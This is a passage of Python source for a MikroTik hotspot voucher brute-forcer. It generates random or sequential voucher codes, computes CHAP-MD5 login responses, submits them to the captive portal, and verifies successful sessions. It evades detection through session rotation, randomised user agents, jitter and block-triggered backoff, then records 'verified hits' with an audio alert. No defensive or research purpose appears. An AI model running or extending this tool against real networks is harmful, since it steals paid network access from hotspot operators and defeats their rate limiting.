        if Config.SUCCESS_URL and Config.SUCCESS_URL not in check_targets:
            check_targets.append(Config.SUCCESS_URL)
        fail_markers = [
            "invalid username or password", "invalid password", "invalid user",
            "user not found", "expired", "no more sessions", "simultaneous session",
            "already logged in", "login failed", "chap-id", "chap-challenge",
        ]
        for target in check_targets:
            try:
                async with session.get(target, timeout=5, allow_redirects=True) as resp:
                    final_low = str(resp.url).lower()
                    body_low = (await resp.text(errors="ignore")).lower()
                    if any(bad in final_low for bad in ["login", "error", "logout"]):
                        return False
                    if "<form" in body_low and ("username" in body_low or "password" in body_low):
                        return False
                    if any(f in body_low for f in fail_markers):
                        return False
                    if any(ok in body_low for ok in [
                        "mikrotik hotspot > status",
                        "you are logged in",
                        "logged in as",
                        "session time left",
                        "bytes in / out",
                        "uptime",
                        "remain",
                    ]):
                        return True
            except Exception:
                continue
        return False


    def apply_session_report(self, report_path: str = "mikrotik_session_report.json") -> bool:
        """Load recommended_paths and session_consistency from a probe JSON report."""
        try:
            import json
            if not os.path.exists(report_path):
                return False
            with open(report_path, "r", encoding="utf-8", errors="ignore") as f:
                data = json.load(f)
            rec = data.get("recommended_paths") or {}
            sc = data.get("session_consistency") or {}
            if rec.get("login_url"):
                Config.LOGIN_URL = rec["login_url"]
            if rec.get("status_url"):
                Config.SUCCESS_URL = rec["status_url"]
            if rec.get("logout_url"):
                Config.LOGOUT_URL = rec["logout_url"]
            if rec.get("origin"):
                self._gateway_origin = rec["origin"]
            if rec.get("method") in ("GET", "POST"):
                self._detected_method = rec["method"]
            if "chap_required" in rec:
                self._detected_chap = bool(rec["chap_required"]) and Config.USE_CHAP
            self._chap_changes_per_get = bool(sc.get("chap_changes_per_get", True))
            self._cookies_present = bool(rec.get("cookies_present", False))
            fields = rec.get("fields") or {}
            if fields.get("user_field"):
                self._user_field = fields["user_field"]
            if fields.get("pass_field"):
                self._pass_field = fields["pass_field"]
            if isinstance(fields.get("hidden_fields"), dict):
                self._extra_fields = dict(fields["hidden_fields"])
            self._gateway_locked = True
            return True
        except Exception:
            return False

    async def probe_post_session_flow(self, test_user: str = "probe_check", test_pass: str = "") -> Dict[str, object]:
        """Dry-run session flow: GET login -> CHAP -> POST (no redirect) -> inspect Location/Set-Cookie -> status/logout."""
        session = await self.get_session()
        login_url = Config.LOGIN_URL
        headers = {
            "User-Agent": random.choice(self._user_agents),
            "Referer": login_url,
            "Origin": self._gateway_origin,
        }
        chap_id, chap_challenge = await self._fetch_session_chap(session, login_url, headers)
        pwd = compute_chap_md5(chap_id, test_pass, chap_challenge) if (self._detected_chap and chap_id and chap_challenge) else test_pass
        payload: Dict[str, str] = dict(self._extra_fields)
        payload[self._user_field] = test_user
        if self._pass_field:
            payload[self._pass_field] = pwd
        payload.setdefault("dst", "http://detectportal.firefox.com/success.txt")

        flow: Dict[str, object] = {
            "login_url": login_url,
            "method": self._detected_method,
            "chap_used": bool(chap_id and chap_challenge),
            "post_status": None,
            "location": "",
            "set_cookie": [],
            "status_page_status": None,
        }
        try:
            if self._detected_method == "GET":
                ctx = session.get(login_url, params=payload, headers=headers, allow_redirects=False)
            else:
                ctx = session.post(login_url, data=payload, headers=headers, allow_redirects=False)
            async with ctx as resp:
                flow["post_status"] = resp.status
                flow["location"] = resp.headers.get("Location", "")
                flow["set_cookie"] = [v.decode("latin1", "ignore") for k, v in resp.raw_headers if k.lower() == b"set-cookie"]
        except Exception as exc:
            flow["post_error"] = f"{type(exc).__name__}: {exc}"

        try:
            async with session.get(Config.SUCCESS_URL, headers=headers, allow_redirects=False) as s_resp:
                flow["status_page_status"] = s_resp.status
                flow["status_location"] = s_resp.headers.get("Location", "")
        except Exception as exc:
            flow["status_error"] = f"{type(exc).__name__}: {exc}"
        return flow

    async def _fetch_session_chap(
        self,
        session: aiohttp.ClientSession,
        login_url: str,
        headers: Dict[str, str],
    ) -> Tuple[Optional[str], Optional[str]]:
        try:
            async with session.get(login_url, headers=headers, timeout=5, allow_redirects=True) as resp:
                html = await resp.text(errors="ignore")
                action_m = re.search(r'<form[^>]*action=["\']?([^"\'\s>]+)["\']?', html, re.I)
                if not self._gateway_locked and action_m and action_m.group(1).strip():
                    resolved_action = urljoin(str(resp.url), action_m.group(1).strip())
                    if resolved_action:
                        Config.LOGIN_URL = resolved_action
                chap_match = re.search(
                    r"hexMD5\(\s*['\"]([^'\"]+)['\"]\s*\+\s*[^+]+\+\s*['\"]([^'\"]+)['\"]\s*\)",
                    html,
                )
                if chap_match:
                    return chap_match.group(1), chap_match.group(2)
                id_m = re.search(r'name=["\']chap-id["\'][^>]*value=["\']([^"\']*)["\']', html, re.I)
                ch_m = re.search(r'name=["\']chap-challenge["\'][^>]*value=["\']([^"\']*)["\']', html, re.I)
                if id_m and ch_m and id_m.group(1) and ch_m.group(1):
                    return id_m.group(1), ch_m.group(1)
        except Exception:
            pass
        return None, None

    async def _commit_login_session(self, voucher: str, password_candidates: List[str], headers: Dict[str, str]) -> Tuple[bool, str]:
        """Ensure the hit voucher has an active IP/MAC session on the detected gateway."""
        session = await self.get_session()
        login_url = Config.LOGIN_URL
        status_url = Config.SUCCESS_URL

        for raw_pwd in password_candidates:
            for refresh_chap in (False, True):
                if refresh_chap:
                    self._cached_chap = None
                chap_id, chap_challenge = None, None
                if self._detected_chap:
                    if not self._chap_changes_per_get and self._cached_chap:
                        chap_id, chap_challenge = self._cached_chap
                    else:
                        chap_id, chap_challenge = await self._fetch_session_chap(session, login_url, headers)
                        if chap_id and chap_challenge:
                            self._cached_chap = (chap_id, chap_challenge)
                pwd_val = (
                    compute_chap_md5(chap_id, raw_pwd, chap_challenge)
                    if (self._detected_chap and chap_id and chap_challenge)
                    else raw_pwd
                )
                payload: Dict[str, str] = dict(self._extra_fields)
                payload[self._user_field] = voucher
                if self._pass_field:
                    payload[self._pass_field] = pwd_val
                payload["dst"] = status_url
                payload.setdefault("popup", "true")

                try:
                    if self._detected_method == "GET":
                        ctx = session.get(login_url, params=payload, headers=headers, allow_redirects=True)
                    else:
                        ctx = session.post(login_url, data=payload, headers=headers, allow_redirects=True)
                    async with ctx as resp:
                        loc = resp.headers.get("Location", "") or str(resp.url)
                        body_low = (await resp.text(errors="ignore")).lower()
                        if self._is_success_response(resp.status, loc, body_low) or await self._verify_usable_session(loc):
                            return True, loc or status_url
                except Exception:
                    continue

        if await self._verify_usable_session(status_url):
            return True, status_url
        return False, status_url

    async def check_voucher(self, voucher: str) -> Tuple[CheckResult, Optional[str], int, int]:
        login_url = Config.LOGIN_URL
        raw_password = self._get_password_for_voucher(voucher)
        headers = {
            "User-Agent": random.choice(self._user_agents),
            "Referer": login_url,
            "Origin": self._gateway_origin,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Connection": "keep-alive",
        }

        retry_delay = 0.3
        err_count = 0
        limit_count = 0
        max_retries = 3

        while not self._stop_scan and (err_count + limit_count) < max_retries:
            while self._pause_scan and not self._stop_scan:
                await asyncio.sleep(0.2)
            if self._stop_scan:
                break

            try:
                session = await self.get_session()
                final_password = raw_password

                if self._detected_chap:
                    if not self._chap_changes_per_get and self._cached_chap:
                        chap_id, chap_challenge = self._cached_chap
                    else:
                        chap_id, chap_challenge = await self._fetch_session_chap(session, login_url, headers)
                        if chap_id and chap_challenge:
                            self._cached_chap = (chap_id, chap_challenge)
                    if chap_id and chap_challenge:
                        final_password = compute_chap_md5(chap_id, raw_password, chap_challenge)

                payload: Dict[str, str] = dict(self._extra_fields)
                payload[self._user_field] = voucher
                if self._pass_field:
                    payload[self._pass_field] = final_password
                if "dst" not in payload:
                    payload["dst"] = "http://detectportal.firefox.com/success.txt"
                if "popup" not in payload:
                    payload["popup"] = "true"

                if self._detected_method == "GET":
                    req_ctx = session.get(login_url, params=payload, headers=headers, allow_redirects=False)
                else:
                    req_ctx = session.post(login_url, data=payload, headers=headers, allow_redirects=False)

                async with self._counter_lock:
                    self._req_counter += 1
                    should_rotate = (
                        Config.SESSION_ROTATE_EVERY > 0
                        and (self._req_counter % Config.SESSION_ROTATE_EVERY == 0)
                    )
                if should_rotate:
                    await self.rotate_session()
                    session = await self.get_session()
                    if self._detected_method == "GET":
                        req_ctx = session.get(login_url, params=payload, headers=headers, allow_redirects=False)
                    else:
                        req_ctx = session.post(login_url, data=payload, headers=headers, allow_redirects=False)
                await asyncio.sleep(random.uniform(Config.JITTER_MIN, Config.JITTER_MAX) * self._delay_multiplier)
                req_start = time.monotonic()
                async with req_ctx as resp:
                    resp_time = time.monotonic() - req_start
                    if resp_time > 1.0:
                        self._delay_multiplier = min(3.0, self._delay_multiplier * 1.2)
                    elif resp_time < 0.2:
                        self._delay_multiplier = max(0.5, self._delay_multiplier * 0.95)
                    status = resp.status
                    headers_dict = dict(resp.headers)
                    location = headers_dict.get('Location', '')
                    text = ""
                    low = ""

                    if status == 200:
                        text = await resp.text(errors="ignore")
                        low = text.lower()

                    if self._is_success_response(status, location, low):
                        candidate_url = location or Config.SUCCESS_URL
                        if await self._verify_usable_session(candidate_url):
                            return CheckResult.FOUND, candidate_url, err_count, limit_count
                        return CheckResult.INVALID, None, err_count, limit_count

                    if status in (301, 302, 307, 308):
                        return CheckResult.INVALID, None, err_count, limit_count

                    elif status == 200:
                        if "simultaneous session" in low or "already logged in" in low or "no more sessions" in low:
                            return CheckResult.BUSY, None, err_count, limit_count
                        if "requires authorization" in low or "authorization required" in low or "expired" in low or "credit limit" in low:
                            return CheckResult.EXPIRED, None, err_count, limit_count

                        meta_match = re.search(
                            r'<meta\s+http-equiv=["\']refresh["\']\s+content=["\'][^\"\']*url=["\']?([^\"\' >]+)["\']?',
                            text,
                            re.IGNORECASE
                        )
                        if meta_match:
                            refresh_url = urljoin(login_url, meta_match.group(1).strip())
                            if self._is_success_response(302, refresh_url, low):
                                if await self._verify_usable_session(refresh_url):
                                    return CheckResult.FOUND, refresh_url, err_count, limit_count
                            return CheckResult.INVALID, None, err_count, limit_count

                        return CheckResult.INVALID, None, err_count, limit_count

                    elif self._is_ip_blocked_response(status, low):
                        limit_count += 1
                        self._consecutive_blocks += 1
                        if self._consecutive_blocks >= self._max_block_streak:
                            self._status_msgs = [
                                f"{RED}[!] Ban Guard : Sustained block ({self._consecutive_blocks}x, HTTP {status}) — stopping to protect IP/MAC{RESET}"
                            ]
                            self._stop_scan = True
                            return CheckResult.INVALID, None, err_count, limit_count
                        cooldown = Config.COOLDOWN_ON_BLOCK * (2 ** min(3, limit_count - 1)) + random.uniform(3.0, 9.0)
                        self._delay_multiplier = min(6.0, self._delay_multiplier * 1.8)
                        self._status_msgs = [
                            f"{YELLOW}[!] Anti-Block Guard : Backing off {cooldown:.1f}s & rotating session (HTTP {status}){RESET}"
                        ]
                        self._cached_chap = None
                        await self.rotate_session()
                        await asyncio.sleep(cooldown)
                        retry_delay = min(retry_delay * 1.8, 15)
                        continue

                    elif status >= 500:
                        err_count += 1
                        await asyncio.sleep(min(retry_delay * 2, 10))
                        retry_delay = min(retry_delay * 1.5, 10)
                        continue

                    else:
                        return CheckResult.INVALID, None, err_count, limit_count

            except (asyncio.TimeoutError, aiohttp.ClientError):
                if self._stop_scan:
                    return CheckResult.INVALID, None, err_count, limit_count
                err_count += 1
                await asyncio.sleep(min(retry_delay * 2, 10))
                retry_delay = min(retry_delay * 1.5, 10)
                continue

            except Exception as e:
                if self._stop_scan:
                    return CheckResult.INVALID, None, err_count, limit_count
                err_count += 1
                if self.debug:
                    logger.error(f"{voucher} -> {e}")
                await asyncio.sleep(1.5)
                continue

        return CheckResult.INVALID, None, err_count, limit_count

    async def check_with_host_check(self, voucher: str) -> Tuple[CheckResult, Optional[str], int, int]:
        if self._stop_scan:
            return CheckResult.INVALID, None, 0, 0
        while self._pause_scan and not self._stop_scan:
            await asyncio.sleep(0.2)
        if self._stop_scan:
            return CheckResult.INVALID, None, 0, 0
        return await self.check_voucher(voucher)

    async def handle_hit(self, voucher: str, redirect_url: str = ""):
        ts = get_timestamp()
        redir = redirect_url if redirect_url else Config.SUCCESS_URL
        existing_codes = {c for c, _, _ in self._hits_list}
        if voucher not in existing_codes:
            self._hits_list.append((voucher, ts, redir))
        self._last_hit = (voucher, ts, redir)

        await self.save_found_async(voucher, redir)
        await self.save_tested_async(voucher)

        self.apk_ui.state_label = "RUNNING"
        self.apk_ui.session_status = "VERIFIED HIT"
        self.apk_ui.endpoint = redir
        self.apk_ui.status_msg = f"Verified hit captured: {voucher}"
        self._status_msgs = [
            f"{GREEN}[+] Verified Hit : {voucher} ({redir}){RESET}",
            f"{CYAN}[*] TTS Alert    : Active (Press Enter to mute){RESET}",
        ]
        self._tts.start(voucher)

    def render_dashboard(
        self,
        checked_count: int,
        pct: float,
        speed_per_min: int,
        busy_count: int,
        expired_count: int,
        invalid_count: int,
        current_code: str
    ):
        clear_screen()
        mode_tag = "RANDOM" if Config.SCAN_ORDER_MODE == 1 else "SEQUENTIAL"
        pfx_tag = Config.PREFIX if Config.PREFIX else "NONE"
        chap_tag = "CHAP-MD5" if self._detected_chap else "PLAIN"
        w = 64

        def box_top(title: str):
            return f"{WHITE}+--- {BOLD}{CYAN}{title}{RESET}{WHITE} {'-' * max(1, w - len(title) - 5)}+{RESET}"

        def box_bot():
            return f"{WHITE}+{'-' * w}+{RESET}"

        def box_row(text: str):
            return f"{WHITE}|{RESET} {text}"

        self.apk_ui.tested_count = checked_count
        self.apk_ui.rate_per_min = speed_per_min
        self.apk_ui.progress_pct = pct
        self.apk_ui.busy_count = busy_count
        self.apk_ui.expired_count = expired_count
        self.apk_ui.invalid_count = invalid_count
        self.apk_ui.current_code = current_code
        self.apk_ui.gateway_detected = Config.LOGIN_URL or "AUTO-DETECTING"

        print(box_top("MG KHANT MIKROTIK SCANNER"))
        print(box_row(f"MODE   : {mode_tag} ({self._detected_method}/{chap_tag}) | Hits: {GREEN}{len(self._hits_list)}{RESET}"))
        print(box_row(f"PORTAL : {CYAN}{self.apk_ui.gateway_detected}{RESET}"))
        print(box_bot())

        print(box_top("TELEMETRY"))
        print(box_row(f"Tested : {BOLD}{checked_count:,}{RESET}        Rate    : {YELLOW}{speed_per_min:,}/min{RESET}      Done : {CYAN}{pct:.2f}%{RESET}"))
        print(box_row(f"Busy   : {BLUE}{busy_count}{RESET}           Expired : {YELLOW}{expired_count}{RESET}           Bad  : {RED}{invalid_count}{RESET}"))
        print(box_row(f"Probe  : {MAGENTA}{BOLD}{current_code}{RESET}   Prefix: {pfx_tag}"))
        print(box_bot())

        hits_to_show = self._hits_list[-20:]
        print(box_top(f"VERIFIED HITS [{len(hits_to_show)}/{len(self._hits_list)}]"))
        if hits_to_show:
            for idx, (h_code, h_ts, _) in enumerate(hits_to_show, 1):
                print(box_row(f"{GREEN}{idx:02d}.{RESET} {YELLOW}{BOLD}{h_code}{RESET}  {WHITE}| {h_ts}{RESET}"))
        else:
            print(box_row(f"{WHITE}No verified hits yet.{RESET}"))
        print(box_bot())

        bar_len = 40
        done_blocks = int(bar_len * max(0.0, min(100.0, pct)) / 100.0)
        meter = f"{GREEN}{'#' * done_blocks}{RESET}{WHITE}{'.' * (bar_len - done_blocks)}{RESET}"
        print(box_top("PROGRESS"))
        print(box_row(f"Meter  : [{meter}]"))
        print(box_row(f"Keys   : {WHITE}Ctrl+C{RESET} Save & Exit | {WHITE}Enter{RESET} Mute TTS"))
        print(box_bot())
        sys.stdout.flush()

    async def run_configured_scan(self):
        if not await self.hard_pre_scan_check():
            return

        tested = load_tested()
        self._hits_list = load_found_entries()
        self._last_hit = self._hits_list[-1] if self._hits_list else None
        self._status_msgs = []
        self._stop_scan = False
        self._pause_scan = False

        semaphore = asyncio.Semaphore(Config.SEMAPHORE_LIMIT)
        checked = 0
        busy_count = 0
        expired_count = 0
        invalid_count = 0
        current_code = (Config.PREFIX + ("-" * max(1, Config.VOUCHER_LENGTH - len(Config.PREFIX))))
        start_time = time.time()
        last_update = 0.0
        hit_lock = asyncio.Lock()

        # Mode 2: Sequential scan
        if Config.SCAN_ORDER_MODE == 2:
            if Config.CHAR_TYPE_MODE == 1:
                start_num, end_num = compute_prefix_bounds(Config.PREFIX, Config.VOUCHER_LENGTH)
                total_range = max(1, end_num - start_num + 1)
                total_checked = len(tested)
                invalid_count = len(tested)
                current_code = str(start_num)
                session_checked = 0

                async def bounded_seq(voucher: str):
                    nonlocal busy_count, expired_count, invalid_count, total_checked, session_checked
                    if self._stop_scan:
                        return
                    async with semaphore:
                        while self._pause_scan and not self._stop_scan:
                            await asyncio.sleep(0.2)
                        if self._stop_scan:
                            return

                        res, redir, _, _ = await self.check_with_host_check(voucher)
                        total_checked += 1
                        session_checked += 1

                        if res == CheckResult.FOUND:
                            async with hit_lock:
                                if not self._pause_scan and not self._stop_scan:
                                    self._pause_scan = True
                                    await self.handle_hit(voucher, redir or Config.SUCCESS_URL)
                                    elapsed = max(0.01, time.time() - start_time)
                                    spd = int(session_checked / elapsed * 60)
                                    pct = min(100.0, (session_checked / total_range) * 100)
                                    self.render_dashboard(
                                        total_checked, pct, spd,
                                        busy_count, expired_count, invalid_count, voucher
                                    )
                                    self._pause_scan = False
                        elif res == CheckResult.BUSY:
                            busy_count += 1
                        elif res == CheckResult.EXPIRED:
                            expired_count += 1
                            await self.save_tested_async(voucher)
                        else:
                            invalid_count += 1
                            await self.save_tested_async(voucher)

                batch = []
                try:
                    for num in range(start_num, end_num + 1):
                        if self._stop_scan:
                            break
                        v_str = str(num).zfill(Config.VOUCHER_LENGTH)
                        if v_str in tested:
                            continue
                        batch.append(v_str)

                        if len(batch) >= Config.BATCH_SIZE:
                            current_code = batch[-1]
                            tasks = [bounded_seq(v) for v in batch]
                            await asyncio.gather(*tasks, return_exceptions=True)
                            batch.clear()
                            if self._stop_scan:
                                break

                            now = time.time()
                            if now - last_update >= 0.5:
                                elapsed = max(0.01, now - start_time)
                                speed = int(session_checked / elapsed * 60)
                                pct = min(100.0, ((num - start_num + 1) / total_range) * 100)
                                self.render_dashboard(
                                    total_checked, pct, speed,
                                    busy_count, expired_count, invalid_count, current_code
                                )
                                last_update = now

                            await asyncio.sleep(Config.DELAY_NORMAL * self._delay_multiplier)

                    if batch and not self._stop_scan:
                        current_code = batch[-1]
                        tasks = [bounded_seq(v) for v in batch]
                        await asyncio.gather(*tasks, return_exceptions=True)

                except KeyboardInterrupt:
                    self._stop_scan = True

                elapsed = max(0.01, time.time() - start_time)
                speed = int(session_checked / elapsed * 60)
                self.render_dashboard(
                    total_checked, 100.0, speed,
                    busy_count, expired_count, invalid_count, current_code
                )
                print(f"\n{YELLOW}[*] Sequential scan finished or stopped.{RESET}")
                return
            else:
                chars = _get_charset_for_mode(Config.CHAR_TYPE_MODE)
                rem = max(1, Config.VOUCHER_LENGTH - len(Config.PREFIX))
                total_steps = max(1, len(chars) ** rem)
                idx = 0
                session_checked = 0

                async def bounded_alpha_seq(voucher: str):
                    nonlocal busy_count, expired_count, invalid_count, checked, session_checked
                    if self._stop_scan:
                        return
                    async with semaphore:
                        while self._pause_scan and not self._stop_scan:
                            await asyncio.sleep(0.2)
                        if self._stop_scan:
                            return
                        res, redir, _, _ = await self.check_with_host_check(voucher)
                        checked += 1
                        session_checked += 1
                        if res == CheckResult.FOUND:
                            async with hit_lock:
                                if not self._pause_scan and not self._stop_scan:
                                    self._pause_scan = True
                                    await self.handle_hit(voucher, redir or Config.SUCCESS_URL)
                                    elapsed = max(0.01, time.time() - start_time)
                                    spd = int(session_checked / elapsed * 60)
                                    pct = min(100.0, (session_checked / total_steps) * 100)
                                    self.render_dashboard(checked, pct, spd, busy_count, expired_count, invalid_count, voucher)
                                    self._pause_scan = False
                        elif res == CheckResult.BUSY:
                            busy_count += 1
                        elif res == CheckResult.EXPIRED:
                            expired_count += 1
                            await self.save_tested_async(voucher)
                        else:
                            invalid_count += 1
                            await self.save_tested_async(voucher)

                batch = []
                base = len(chars)
                try:
                    while idx < total_steps and not self._stop_scan:
                        n = idx
                        suffix_chars = []
                        for _ in range(rem):
                            suffix_chars.append(chars[n % base])
                            n //= base
                        suffix_str = "".join(reversed(suffix_chars))
                        voucher = (Config.PREFIX + suffix_str)[:Config.VOUCHER_LENGTH]
                        idx += 1
                        if voucher in tested:
                            continue
                        batch.append(voucher)
                        if len(batch) >= Config.BATCH_SIZE:
                            current_code = batch[-1]
                            await asyncio.gather(*[bounded_alpha_seq(v) for v in batch], return_exceptions=True)
                            batch.clear()
                            now = time.time()
                            if now - last_update >= 0.5:
                                elapsed = max(0.01, now - start_time)
                                speed = int(session_checked / elapsed * 60)
                                pct = min(100.0, (idx / total_steps) * 100)
                                self.render_dashboard(checked, pct, speed, busy_count, expired_count, invalid_count, current_code)
                                last_update = now
                            await asyncio.sleep(Config.DELAY_NORMAL * self._delay_multiplier)
                    if batch and not self._stop_scan:
                        current_code = batch[-1]
                        await asyncio.gather(*[bounded_alpha_seq(v) for v in batch], return_exceptions=True)
                except KeyboardInterrupt:
                    self._stop_scan = True

                elapsed = max(0.01, time.time() - start_time)
                speed = int(session_checked / elapsed * 60)
                self.render_dashboard(checked, 100.0, speed, busy_count, expired_count, invalid_count, current_code)
                print(f"\n{YELLOW}[*] Sequential scan finished or stopped.{RESET}")
                return

        # Mode 1: Random scan
        count = Config.MAX_ATTEMPTS

        async def check_random():
            nonlocal checked, busy_count, expired_count, invalid_count, current_code, last_update
            if self._stop_scan:
                return
            async with semaphore:
                while self._pause_scan and not self._stop_scan:
                    await asyncio.sleep(0.2)
                if self._stop_scan:
                    return

                voucher = ""
                for _ in range(200):
                    cand = generate_voucher(Config.PREFIX)
                    if cand not in tested and is_valid_voucher_format(cand):
                        voucher = cand
                        tested.add(cand)
                        break

                if not voucher:
                    return

                current_code = voucher
                checked += 1
                res, redir, _, _ = await self.check_with_host_check(voucher)

                if res == CheckResult.FOUND:
                    async with hit_lock:
                        if not self._pause_scan and not self._stop_scan:
                            self._pause_scan = True
                            await self.handle_hit(voucher, redir or Config.SUCCESS_URL)
                            elapsed = max(0.01, time.time() - start_time)
                            spd = int(checked / elapsed * 60)
                            pct = min(100.0, (checked / count) * 100) if count > 0 else 0.0
                            self.render_dashboard(
                                checked, pct, spd,
                                busy_count, expired_count, invalid_count, voucher
                            )
                            self._pause_scan = False
                    return
                elif res == CheckResult.BUSY:
                    busy_count += 1
                elif res == CheckResult.EXPIRED:
                    expired_count += 1
                    await self.save_tested_async(voucher)
                else:
                    invalid_count += 1
                    await self.save_tested_async(voucher)

                now = time.time()
                if now - last_update >= 0.5:
                    elapsed = max(0.01, now - start_time)
                    speed = int(checked / elapsed * 60)
                    pct = min(100.0, (checked / count) * 100) if count > 0 else 0.0
                    self.render_dashboard(
                        checked, pct, speed,
                        busy_count, expired_count, invalid_count, current_code
                    )
                    last_update = now

        try:
            batch_tasks = []
            while (count == 0 or checked < count) and not self._stop_scan:
                batch_tasks.append(asyncio.create_task(check_random()))
                if len(batch_tasks) >= Config.BATCH_SIZE:
                    await asyncio.gather(*batch_tasks, return_exceptions=True)
                    batch_tasks.clear()
                    if self._stop_scan:
                        break
                await asyncio.sleep(Config.DELAY_NORMAL * self._delay_multiplier)

            if batch_tasks and not self._stop_scan:
                await asyncio.gather(*batch_tasks, return_exceptions=True)

        except KeyboardInterrupt:
            self._stop_scan = True

        elapsed = max(0.01, time.time() - start_time)
        speed = int(checked / elapsed * 60)
        pct = 100.0 if count > 0 else 0.0
        self.render_dashboard(
            checked, pct, speed,
            busy_count, expired_count, invalid_count, current_code
        )
        print(f"\n{YELLOW}[*] Random scan finished or stopped.{RESET}")


# ==================== STREAMLINED AUTO-DIRECT SETUP ====================
def _ask_choice(step_num: int, title: str, options: List[Tuple[str, str]], default_key: str, error_msg: str = "Invalid choice. Try again.") -> str:
    valid_keys = {k for k, _ in options}
    while True:
        show_banner()
        print(f"  {BOLD}{CYAN}STEP {step_num} // {title}{RESET}")
        print(f"  {WHITE}------------------------------------------------------------{RESET}")
        for key, label in options:
            print(f"  {GREEN}[{key}]{RESET} {label}")
        print(f"  {WHITE}------------------------------------------------------------{RESET}")
        raw = input(f"  {YELLOW}Select [{default_key}]:{RESET} ").strip()
        if not raw:
            return default_key
        if raw in valid_keys:
            return raw
        print(f"  {RED}[!] {error_msg}{RESET}")
        time.sleep(0.8)


def setup_config():
    pmode = _ask_choice(
        1,
        "PASSWORD MODE",
        [
            ("1", "Blank Password"),
            ("2", "Voucher = Password"),
            ("3", "Custom Password"),
        ],
        "1",
        "Enter 1, 2, or 3."
    )
    Config.PASSWORD_MODE = int(pmode)
    if Config.PASSWORD_MODE == 3:
        while True:
            show_banner()
            print(f"  {BOLD}{CYAN}STEP 1B // CUSTOM PASSWORD{RESET}")
            print(f"  {WHITE}------------------------------------------------------------{RESET}")
            pwd = input(f"  {YELLOW}Enter password:{RESET} ").strip()
            if pwd:
                Config.CUSTOM_PASSWORD = pwd
                break
            print(f"  {RED}[!] Password cannot be empty.{RESET}")
            time.sleep(0.8)

    ctype = _ask_choice(
        2,
        "CHARACTER SET",
        [
            ("1", "Number (0-9)"),
            ("2", "English UPPERCASE (A-Z)"),
            ("3", "english lowercase (a-z)"),
            ("4", "Mixed UPPERCASE (0-9, A-Z)"),
            ("5", "mixed lowercase (0-9, a-z)"),
        ],
        "1",
        "Enter 1 to 5."
    )
    Config.CHAR_TYPE_MODE = int(ctype)

    length_map = {"1": 4, "2": 5, "3": 6, "4": 7, "5": 8}
    lchoice = _ask_choice(
        3,
        "VOUCHER LENGTH",
        [
            ("1", "4 characters"),
            ("2", "5 characters"),
            ("3", "6 characters"),
            ("4", "7 characters"),
            ("5", "8 characters"),
        ],
        "3",
        "Enter 1 to 5."
    )
    Config.VOUCHER_LENGTH = length_map[lchoice]

    och = _ask_choice(
        4,
        "SCAN SEQUENCE",
        [
            ("1", "Random"),
            ("2", "Sequential"),
        ],
        "1",
        "Enter 1 or 2."
    )
    Config.SCAN_ORDER_MODE = int(och)

    while True:
        show_banner()
        print(f"  {BOLD}{CYAN}STEP 5 // PREFIX{RESET}")
        print(f"  {WHITE}------------------------------------------------------------{RESET}")
        print(f"  {WHITE}[ENTER]{RESET} No prefix (none)")
        print(f"  {WHITE}[TEXT] {RESET} Custom prefix shorter than {Config.VOUCHER_LENGTH} chars")
        print(f"  {WHITE}------------------------------------------------------------{RESET}")
        pfx = input(f"  {YELLOW}Prefix [NONE]:{RESET} ").strip()
        if not pfx:
            Config.PREFIX = ""
            break
        if is_valid_prefix(pfx):
            Config.PREFIX = pfx
            break
        print(f"  {RED}[!] Prefix must be shorter than {Config.VOUCHER_LENGTH} and match character set.{RESET}")
        time.sleep(1.0)

    if Config.SCAN_ORDER_MODE == 1:
        while True:
            show_banner()
            print(f"  {BOLD}{CYAN}STEP 6 // MAX ATTEMPTS{RESET}")
            print(f"  {WHITE}------------------------------------------------------------{RESET}")
            print(f"  {WHITE}[0]    {RESET} Unlimited")
            print(f"  {WHITE}[NUMBER]{RESET} Stop after N attempts")
            print(f"  {WHITE}------------------------------------------------------------{RESET}")
            raw_att = input(f"  {YELLOW}Max attempts [0]:{RESET} ").strip()
            if not raw_att:
                Config.MAX_ATTEMPTS = 0
                break
            if raw_att.isdigit() and int(raw_att) >= 0:
                Config.MAX_ATTEMPTS = int(raw_att)
                break
            print(f"  {RED}[!] Enter a non-negative number (0 or higher).{RESET}")
            time.sleep(0.8)

    show_banner()
    print(f"  {GREEN}[OK] Auto-direct engaged -> probing hotspot & starting scan...{RESET}")


# ==================== MAIN ====================
async def main():
    show_banner()
    tool = VoucherTool()
    while True:
        show_banner()
        print(f"  {BOLD}{CYAN}APK CONTROL PANEL{RESET}")
        print(f"  {WHITE}------------------------------------------------------------{RESET}")
        print(f"  {GREEN}[1]{RESET} Start Scanner   (Auto-detect session + instant auto-login)")
        print(f"  {RED}[2]{RESET} Stop Scanner    (Abort & save progress)")
        print(f"  {YELLOW}[3]{RESET} Configure Scan  (Password / Charset / Length / Prefix)")
        print(f"  {WHITE}[0]{RESET} Exit")
        print(f"  {WHITE}------------------------------------------------------------{RESET}")
        choice = input(f"  {YELLOW}Action [1]:{RESET} ").strip() or "1"
        if choice == "1":
            tool.start_scanner()
            try:
                await tool.run_configured_scan()
            except KeyboardInterrupt:
                tool.stop_scanner()
                await tool.flush_tested()
            tool.apk_ui.set_stopped("Scanner stopped by user")
            input(f"  {CYAN}Press Enter to return to APK panel...{RESET}")
        elif choice == "2":
            tool.stop_scanner()
            await tool.flush_tested()
            tool.apk_ui.set_stopped("Scanner stopped")
            print(f"  {RED}[!] Stop Scanner triggered. Progress flushed.{RESET}")
            time.sleep(0.8)
        elif choice == "3":
            setup_config()
        elif choice == "0":
            tool.stop_scanner()
            break
    await tool.close_session()


# === EMBEDDED UI ===
# Dark theme palette matching the uploaded screenshots
BG_DARK = (0.04, 0.06, 0.10, 1)
HEADER_BG = (0.08, 0.10, 0.14, 1)
CARD_BG = (0.06, 0.10, 0.16, 1)
CARD_BORDER = (0.14, 0.30, 0.45, 1)
INPUT_BG = (0.03, 0.05, 0.09, 1)
BLUE_BTN = (0.06, 0.56, 0.88, 1)
GREEN_BTN = (0.09, 0.56, 0.34, 1)
RED_BTN = (0.82, 0.22, 0.22, 1)
TEXT_WHITE = (0.94, 0.96, 0.99, 1)
TEXT_MUTED = (0.55, 0.65, 0.75, 1)
TEXT_CYAN = (0.20, 0.85, 0.95, 1)
TEXT_GREEN = (0.22, 0.92, 0.52, 1)
TEXT_AMBER = (0.98, 0.76, 0.25, 1)
def style_card(widget, bg=CARD_BG, border=CARD_BORDER, radius=14):
    with widget.canvas.before:
        Color(*bg)
        rect = RoundedRectangle(pos=widget.pos, size=widget.size, radius=[dp(radius)])
